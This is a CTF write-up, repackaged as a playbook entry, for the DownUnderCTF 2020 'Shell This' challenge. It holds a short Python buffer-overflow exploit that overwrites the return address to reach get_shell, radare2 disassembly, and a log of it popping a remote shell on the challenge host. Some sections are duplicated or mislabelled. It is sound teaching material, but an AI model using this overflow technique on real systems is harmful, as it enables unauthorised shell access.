# Shell This

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE069CA767933102`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/DownUnderCTF2020/readme.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/DownUnderCTF2020/readme.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** CTF Collection
**Difficulty:** 

## Description

I played this CTF mainly because I was chilling out and wanted to try out some challenges from the CTF and since Faith was the author of some challenges I wanted to try those out. I managed to do the following challenges:-

## Concept

I played this CTF mainly because I was chilling out and wanted to try out some challenges from the CTF and since Faith was the author of some challenges I wanted to try those out. I managed to do the following challenges:-

## Objective

Reproduce the documented solution for Shell This and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding offset

## Tools

python, pwntools, gdb, file, radare2

## Phases

### analysis: Finding offset

Usually I had to go with gef's pattern create or pwntools's cyclic but using radare2:- Since the local variable which is taking our input is of size rbp - 0x30, we can then add 8 bytes more to it to get the offset to RIP. When the number of local variables would be more than 1, use pattern create from gef. Here's the exploit:- Running the exploit:-

```py
from roppy import *

p = remote("chal.duc.tf", 30002)
elf = ELF("shellthis")

payload = b"A"*56
payload += p64(elf.function("get_shell"))

p.sendlineafter(": ", payload)
p.interactive()
```

**Expected:** [0x004005a0]> pdf @sym.vuln
            ; CALL XREF from main @ 0x400729
┌ 45: sym.vuln ();
│           ; var char *s @ rbp-0x30
│           0x004006e7      55             push rbp                    ; shellthis.c:14
│           0x004006e8      4889e5         mov rbp, rsp
│           0x004006eb      4883ec30       sub rsp, 0x30

-- snip --
...
1 [01:01:26] vagrant@oracle(oracle) DUCTF> python3 shellthis.py 
[+] Opening connection to chal.duc.tf on port 30002: Done
[*] Analyzing /home/vagrant/CTFs/DUCTF/shellthis
[*] Switching to interactive mode
$ cat flag.txt
<REDACTED_FLAG>
$ 
[*] Interrupted
[*] Closed connection to chal.duc.tf port 30002

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/DownUnderCTF2020/readme.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/DownUnderCTF2020/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
